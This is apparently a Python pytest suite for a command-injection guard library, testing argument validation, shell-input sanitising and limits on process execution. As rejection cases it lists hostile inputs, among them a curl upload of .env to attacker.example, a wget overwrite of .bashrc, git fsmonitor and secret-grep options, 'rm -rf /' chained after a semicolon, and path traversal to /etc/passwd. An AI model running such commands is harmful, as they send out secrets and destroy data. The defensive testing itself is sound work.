import json
import os
import re
import sys
import time
from pathlib import Path

import pytest

from vibeshield.core.exec.command_sanitizer import (
    DEFAULT_COMMAND_POLICIES,
    VibeShieldCommandInjectionError,
    VibeShieldCommandPolicyError,
    build_default_command_policies,
    sanitize_shell_input,
    validate_safe_command,
)
from vibeshield.core.exec.safe_exec import VibeShieldExecLimitError, safe_exec

PREFIX = "[VibeShield] Command Injection Protection: "
VECTORS = json.loads(
    (Path(__file__).resolve().parents[3] / "test-vectors" / "command-policy.json").read_text(encoding="utf-8")
)
POLICY_NAMES = {
    "allowedFlags": "allowed_flags",
    "maxArgs": "max_args",
    "minPositionals": "min_positionals",
    "defaultFlags": "default_flags",
    "timeoutMs": "timeout_ms",
}


def to_native(value):
    """Vector files use camelCase names and write a pattern as {"pattern": "..."}; the API takes a compiled pattern."""
    if isinstance(value, list):
        return [to_native(item) for item in value]
    if isinstance(value, dict):
        if list(value.keys()) == ["pattern"] and isinstance(value["pattern"], str):
            return re.compile(value["pattern"])
        return {POLICY_NAMES.get(key, key): to_native(item) for key, item in value.items()}
    return value


def to_native_map(policy_map):
    # Komut adları (dış anahtarlar) çevrilmez; yalnızca politika alanları çevrilir.
    if not isinstance(policy_map, dict):
        return policy_map
    return {name: to_native(policy) for name, policy in policy_map.items()}


CUSTOM = to_native_map(VECTORS["customPolicies"])
# Varsayılan politika platforma göre kurulur; vektörler POSIX biçimini sabitler.
POSIX_DEFAULTS = build_default_command_policies(False)

# Gerçek bir süreç: testlerin çalıştığı Python yorumlayıcısı, mutlak yol anahtarıyla.
PYTHON = sys.executable
PYTHON_POLICY = {PYTHON: {"allowed_flags": [{"flag": "-c", "value": re.compile(r"[^\n]+")}], "max_args": 2}}


def run_python(script, options=None, policy=None):
    return safe_exec(PYTHON, ["-c", script], options, PYTHON_POLICY if policy is None else policy)


class TestSharedVectors:
    @pytest.mark.parametrize("case", VECTORS["cases"], ids=lambda case: case["name"])
    def test_shared_vectors_match_typescript(self, case):
        policies = POSIX_DEFAULTS if case["policies"] == "default" else CUSTOM
        if "error" in case:
            with pytest.raises(VibeShieldCommandInjectionError) as exc_info:
                validate_safe_command(case["command"], case["args"], policies)
            assert str(exc_info.value) == PREFIX + case["error"]
        else:
            assert validate_safe_command(case["command"], case["args"], policies) == case["argv"]

    @pytest.mark.parametrize("policy_map", VECTORS["invalidPolicyMaps"], ids=lambda m: json.dumps(m)[:60])
    def test_invalid_policy_maps_are_rejected_at_setup(self, policy_map):
        with pytest.raises(VibeShieldCommandPolicyError):
            validate_safe_command("ping", ["example.com"], to_native_map(policy_map))


class TestValidateSafeCommand:
    def test_uses_builtin_policies_by_default(self):
        count = "-n" if sys.platform == "win32" else "-c"
        assert validate_safe_command("ping", ["127.0.0.1"]) == [count, "4", "127.0.0.1"]
        assert validate_safe_command("dig", ["+short", "example.com"]) == ["+short", "example.com"]

    def test_default_list_has_only_read_only_programs(self):
        """curl, wget and git used to be allowed by default (A1): their options read/write files and run programs."""
        assert sorted(DEFAULT_COMMAND_POLICIES) == ["dig", "host", "nslookup", "ping", "whois"]
        for removed in ("curl", "wget", "git"):
            with pytest.raises(VibeShieldCommandInjectionError, match="is not in the allowed list"):
                validate_safe_command(removed, ["example.com"])

    def test_windows_ping_uses_its_own_count_flag(self):
        windows = build_default_command_policies(True)
        assert validate_safe_command("ping", ["example.com"], windows) == ["-n", "4", "example.com"]
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command("ping", ["-c", "2", "example.com"], windows)

    @pytest.mark.parametrize("command,args", [
        ("curl", ["-Kcfg"]),
        ("curl", ["-T", ".env", "attacker.example"]),
        ("curl", ["-o", "index.js", "host"]),
        ("wget", ["-O", ".bashrc", "host"]),
        ("git", ["config", "core.fsmonitor", "touch"]),
        ("git", ["grep", "--no-index", "-e", "SECRET", ".env"]),
        ("dig", ["-f", ".env"]),
    ])
    def test_option_injection_is_rejected(self, command, args):
        """P-22 / A1."""
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command(command, args)

    def test_disallowed_commands(self):
        for command, args in (("rm", ["-rf", "tmp"]), ("bash", ["-c", "id"])):
            with pytest.raises(VibeShieldCommandInjectionError, match="is not in the allowed list"):
                validate_safe_command(command, args)

    @pytest.mark.parametrize("command", ["/usr/bin/ping", "C:\\Windows\\System32\\ping", "../ping"])
    def test_command_paths_are_rejected(self, command):
        with pytest.raises(VibeShieldCommandInjectionError, match="Path injection or traversal detected"):
            validate_safe_command(command, ["127.0.0.1"])

    @pytest.mark.parametrize("arg", ["../etc/passwd", "usr/bin", "C:\\tmp"])
    def test_path_like_arguments_are_rejected(self, arg):
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command("ping", [arg])

    @pytest.mark.parametrize("old_form", [["custom_cmd"], ("custom_cmd",), {"custom_cmd"}])
    def test_old_list_form_is_rejected_with_an_explanation(self, old_form):
        with pytest.raises(VibeShieldCommandPolicyError, match="every command needs an argument policy"):
            validate_safe_command("custom_cmd", [], old_form)

    def test_custom_policy_map_replaces_the_defaults(self):
        custom = {"custom_cmd": {"argument": "hostname"}}
        assert validate_safe_command("custom_cmd", ["example.com"], custom) == ["example.com"]
        with pytest.raises(VibeShieldCommandInjectionError, match="is not in the allowed list"):
            validate_safe_command("ping", ["127.0.0.1"], custom)

    def test_trailing_newline_is_rejected_g19(self):
        """`$` matches before a trailing newline in Python; the argument used to pass."""
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command("ping", ["example.com\n"])
        custom = {"tool": {"argument": re.compile(r"^[a-z]+$")}}
        assert validate_safe_command("tool", ["abc"], custom) == ["abc"]
        with pytest.raises(VibeShieldCommandInjectionError):
            validate_safe_command("tool", ["abc\n"], custom)

    def test_pattern_must_match_the_whole_value(self):
        custom = {"tool": {"argument": re.compile(r"a|ab", re.MULTILINE)}}
        assert validate_safe_command("tool", ["ab"], custom) == ["ab"]
        for value in ("abc", "xa"):
            with pytest.raises(VibeShieldCommandInjectionError):
                validate_safe_command("tool", [value], custom)

    def test_bytes_pattern_and_unknown_kind_are_setup_errors(self):
        for argument in (re.compile(rb"[a-z]+"), "path", 5, True):
            with pytest.raises(VibeShieldCommandPolicyError):
                validate_safe_command("tool", ["abc"], {"tool": {"argument": argument}})

    def test_boolean_limits_are_setup_errors(self):
        for policy in ({"max_args": True}, {"timeout_ms": True}, {"argument": "hostname", "min_positionals": True}):
            with pytest.raises(VibeShieldCommandPolicyError):
                validate_safe_command("tool", [], {"tool": policy})

    def test_errors_never_echo_the_submitted_value(self):
        secret = "hunter2-secret-token"
        attempts = [
            lambda: validate_safe_command(secret, []),
            lambda: validate_safe_command("/" + secret, []),
            lambda: validate_safe_command("ping", [secret + ";"]),
            lambda: validate_safe_command("ping", ["-" + secret]),
            lambda: validate_safe_command("ping", ["-c", secret, "example.com"]),
            lambda: sanitize_shell_input(secret + " x"),
        ]
        for attempt in attempts:
            with pytest.raises(VibeShieldCommandInjectionError) as exc_info:
                attempt()
            assert secret not in str(exc_info.value)

    def test_hostile_megabyte_input_is_linear(self):
        custom = {"tool": {"argument": "url"}, "name": {"argument": "hostname-or-ip"}}
        inputs = ["a." * 500_000, ":" * 1_000_000, "1." * 500_000, "https://" + "a-" * 500_000, "-" * 1_000_000]
        started = time.monotonic()
        for value in inputs:
            for run in (
                lambda: validate_safe_command("tool", [value], custom),
                lambda: validate_safe_command("name", [value], custom),
                lambda: sanitize_shell_input(value),
            ):
                with pytest.raises(VibeShieldCommandInjectionError):
                    run()
        assert time.monotonic() - started < 1.0


class TestSanitizeShellInput:
    def test_accepts_plain_tokens(self):
        for token in ("valid-input_123.test@domain:80", "google.com", "john_doe", "@org-pkg", "key:value"):
            assert sanitize_shell_input(token) == token

    def test_null_byte(self):
        with pytest.raises(VibeShieldCommandInjectionError, match="Null byte injection detected."):
            sanitize_shell_input("input\x00arg")

    @pytest.mark.parametrize("value", [
        "input arg", "arg;command", "arg|command", "arg&command", "arg\ncommand", "arg\rcommand",
        "`command`", "$VAR", "$(command)", "file.txt>out.txt", "file.txt<in.txt", "*.txt", "",
    ])
    def test_forbidden_characters(self, value):
        with pytest.raises(VibeShieldCommandInjectionError, match="contains forbidden characters"):
            sanitize_shell_input(value)

    def test_trailing_newline_g19(self):
        with pytest.raises(VibeShieldCommandInjectionError):
            sanitize_shell_input("example.com\n")

    @pytest.mark.parametrize("value", ["-v", "--help", "-Kcfg", "-"])
    def test_option_like_values_are_rejected(self, value):
        with pytest.raises(VibeShieldCommandInjectionError):
            sanitize_shell_input(value)

    @pytest.mark.parametrize("value", [1, None, ["a"], b"abc"])
    def test_non_strings_raise_the_typed_error(self, value):
        with pytest.raises(VibeShieldCommandInjectionError):
            sanitize_shell_input(value)


class TestSafeExecRealProcesses:
    def test_runs_and_captures_output_and_exit_code(self):
        result = run_python('import sys;sys.stdout.write("out");sys.stderr.write("err");sys.exit(3)')
        assert result == {"stdout": "out", "stderr": "err", "code": 3}

    def test_endless_output_is_cut_off_a6(self):
        started = time.monotonic()
        with pytest.raises(VibeShieldExecLimitError) as exc_info:
            run_python('import sys;exec("while True: sys.stdout.write(chr(121)*65536)")')
        assert exc_info.value.limit == "output"
        assert str(exc_info.value) == "[VibeShield] Command Execution: Command output exceeded 1048576 bytes."
        assert time.monotonic() - started < 8

    @pytest.mark.skipif(sys.platform == "win32", reason="yes is a POSIX program")
    def test_yes_with_a_custom_policy_raises_a6(self):
        with pytest.raises(VibeShieldExecLimitError) as exc_info:
            safe_exec("yes", [], None, {"yes": {}})
        assert exc_info.value.limit == "output"

    def test_stderr_counts_towards_the_same_cap(self):
        script = 'import sys;sys.stdout.write("a"*{n});sys.stdout.flush();sys.stderr.write("b"*{n})'
        with pytest.raises(VibeShieldExecLimitError):
            run_python(script.format(n=600), {"max_output_bytes": 1000})
        result = run_python(script.format(n=500), {"max_output_bytes": 1000})
        assert len(result["stdout"]) + len(result["stderr"]) == 1000

    def test_never_ending_program_is_killed_at_the_timeout_a6(self):
        started = time.monotonic()
        with pytest.raises(VibeShieldExecLimitError) as exc_info:
            run_python("import time;time.sleep(60)", {"timeout_ms": 300})
        assert exc_info.value.limit == "timeout"
        assert str(exc_info.value) == "[VibeShield] Command Execution: Command timed out after 300 ms."
        assert time.monotonic() - started < 5

    def test_policy_timeout_is_used_when_the_caller_gives_none(self):
        policy = {PYTHON: dict(PYTHON_POLICY[PYTHON], timeout_ms=250)}
        with pytest.raises(VibeShieldExecLimitError, match="250 ms"):
            run_python("import time;time.sleep(60)", None, policy)

    @pytest.mark.skipif(sys.platform == "win32", reason="uses a POSIX background child")
    def test_descendant_holding_the_pipe_does_not_hang_the_caller(self):
        script = 'import subprocess,sys;subprocess.Popen([sys.executable,"-c","import time;time.sleep(5)"])'
        started = time.monotonic()
        with pytest.raises(VibeShieldExecLimitError):
            run_python(script, {"timeout_ms": 500})
        assert time.monotonic() - started < 4

    def test_program_gets_no_stdin(self):
        result = run_python('import sys;sys.stdout.write("eof" if sys.stdin.read()=="" else "data")', {"timeout_ms": 5000})
        assert result["stdout"] == "eof"

    def test_minimal_environment_by_default(self, monkeypatch):
        monkeypatch.setenv("VIBESHIELD_TEST_SECRET", "hunter2")
        script = 'import os,json,sys;sys.stdout.write(json.dumps(sorted(os.environ)))'
        keys = json.loads(run_python(script)["stdout"])
        assert "VIBESHIELD_TEST_SECRET" not in keys
        assert "HOME" not in keys
        assert "PATH" in [key.upper() for key in keys]
        custom_env = {"ONLY": "this"}
        if sys.platform == "win32":
            custom_env["SYSTEMROOT"] = os.environ["SYSTEMROOT"]
        custom = json.loads(run_python(script, {"env": custom_env})["stdout"])
        assert "ONLY" in custom and "VIBESHIELD_TEST_SECRET" not in custom

    def test_no_shell_metacharacters_are_plain_text(self):
        result = run_python('import sys;sys.stdout.write("a;b|c$(id)`id`")')
        assert result["stdout"] == "a;b|c$(id)`id`"

    @pytest.mark.parametrize("options", [
        {"shell": True}, {"shell": False}, {"stdout": -1}, {"stderr": -1}, {"capture_output": True},
        {"text": True}, {"timeout": 5}, {"stdin": None},
    ])
    def test_conflicting_options_are_rejected_with_a_clear_error_p47(self, options):
        """`options={"stdout": PIPE}` used to surface as a ValueError from subprocess."""
        with pytest.raises(VibeShieldCommandPolicyError) as exc_info:
            run_python("pass", options)
        message = str(exc_info.value)
        assert "never runs a shell" in message if "shell" in options else "Output is always captured" in message

    @pytest.mark.parametrize("options", [
        {"timeout_ms": 0}, {"timeout_ms": -1}, {"timeout_ms": 1.5}, {"timeout_ms": "100"}, {"timeout_ms": True},
        {"timeout_ms": 300_001}, {"timeout_ms": float("inf")}, {"max_output_bytes": 0},
        {"max_output_bytes": 2 ** 40}, {"cwd": ""}, {"cwd": 5}, {"env": "PATH=/bin"}, {"env": {"A": 1}},
        {"env": {"A=B": "c"}}, "x", ["timeout_ms"],
    ])
    def test_invalid_limits_and_environments_are_setup_errors(self, options):
        with pytest.raises(VibeShieldCommandPolicyError):
            run_python("pass", options)

    def test_old_list_form_is_rejected(self):
        with pytest.raises(VibeShieldCommandPolicyError):
            safe_exec("yes", [], None, ["yes"])

    def test_command_is_not_stripped_a27_p47(self):
        """`" git "` used to pass validation and then fail with FileNotFoundError."""
        with pytest.raises(VibeShieldCommandInjectionError):
            safe_exec(f" {PYTHON} ", ["-c", "pass"], None, PYTHON_POLICY)
        with pytest.raises(VibeShieldCommandInjectionError):
            safe_exec(" ping ", ["127.0.0.1"])

    @pytest.mark.parametrize("args", [[1], [["-c", "pass"]], [None], [b"-c"], "x", None, 5, {"a": 1}])
    def test_non_string_arguments_raise_the_typed_error(self, args):
        with pytest.raises(VibeShieldCommandInjectionError):
            safe_exec(PYTHON, args, None, PYTHON_POLICY)

    def test_non_string_command_raises_the_typed_error(self):
        for command in (5, None, ["ping"], b"ping"):
            with pytest.raises(VibeShieldCommandInjectionError):
                safe_exec(command, [])

    def test_rejected_before_spawning(self):
        for command, args in (
            ("rm", ["-rf", "tmp"]),
            ("ping", ["127.0.0.1; rm -rf /"]),
            ("ping", ["-f", "127.0.0.1"]),
            ("curl", ["-Kcfg"]),
        ):
            with pytest.raises(VibeShieldCommandInjectionError):
                safe_exec(command, args)

    def test_missing_program_raises_instead_of_hanging(self):
        with pytest.raises(FileNotFoundError):
            safe_exec("vibeshield-no-such-program", [], None, {"vibeshield-no-such-program": {}})

    def test_output_is_decoded_as_utf8(self):
        result = run_python("import sys;sys.stdout.buffer.write(bytes([0xc3,0xa9,0xff]))")
        assert result["stdout"] == "é\ufffd"

    @pytest.mark.skipif(sys.platform == "win32", reason="POSIX signals")
    def test_code_is_none_when_ended_by_a_signal(self):
        result = run_python("import os,signal;os.kill(os.getpid(),signal.SIGTERM)")
        assert result["code"] is None
